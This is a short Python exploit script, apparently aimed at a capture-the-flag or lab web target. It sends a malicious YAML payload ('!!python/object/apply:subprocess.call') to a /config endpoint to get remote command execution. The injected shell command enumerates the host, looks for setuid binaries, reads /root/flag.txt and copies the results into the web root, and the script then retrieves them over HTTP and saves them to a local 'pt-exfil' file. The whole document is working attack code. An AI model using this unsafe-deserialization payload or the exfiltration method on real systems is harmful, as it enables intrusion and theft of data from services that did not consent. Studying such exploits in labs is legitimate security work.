import json, urllib.request, traceback

BASE='https://e144b6e1-6cb8-43e4-a1eb-527ca522abe4.redx.site'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
out=[]
def log(k,v=''):
    out.append(k+'='+ (v if isinstance(v,str) else json.dumps(v)))
def raw(method, path, data=None, ctype='application/x-yaml'):
    h={'User-Agent':UA}
    if data is not None and isinstance(data,str): data=data.encode()
    if data is not None and ctype: h['Content-Type']=ctype
    r=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=40) as resp:
            return resp.status, resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')[:4000]
    except Exception as e:
        return -1, 'ERR '+repr(e)
try:
    recon = "(id; echo ---; ls -la /app; echo ---; find / -perm -4000 -type f -not -path '/proc/*' 2>/dev/null; echo ---; ls -la /root/ 2>&1; echo ---; cat /root/flag.txt 2>&1; echo ---; find / -name 'index-BKt2aAce.js' -not -path '/proc/*' 2>/dev/null) > /tmp/recon.txt 2>&1; D=$(dirname $(find / -name 'index-BKt2aAce.js' -not -path '/proc/*' 2>/dev/null | head -1)); cp /tmp/recon.txt $D/pt-rec.txt 2>/dev/null; cp /tmp/recon.txt $D/../pt-rec.txt 2>/dev/null"
    y = '!!python/object/apply:subprocess.call [["sh","-c",'+json.dumps(recon)+']]\n'
    s,b=raw('POST','/config', y)
    log('CONFIG_POST', f"{s} {b[:400]!r}")
    for p in ['/assets/pt-rec.txt','/pt-rec.txt']:
        s,b=raw('GET',p,ctype=None)
        marker='SPA' if '<title>PyTraix' in b[:400] else 'NOTSPA'
        log('GETBACK '+p, f"{s} {marker}\n{b[:3500]}")
except Exception:
    out.append('FATAL '+traceback.format_exc())
open('pt-exfil.txt','w').write('\n\n'.join(out))
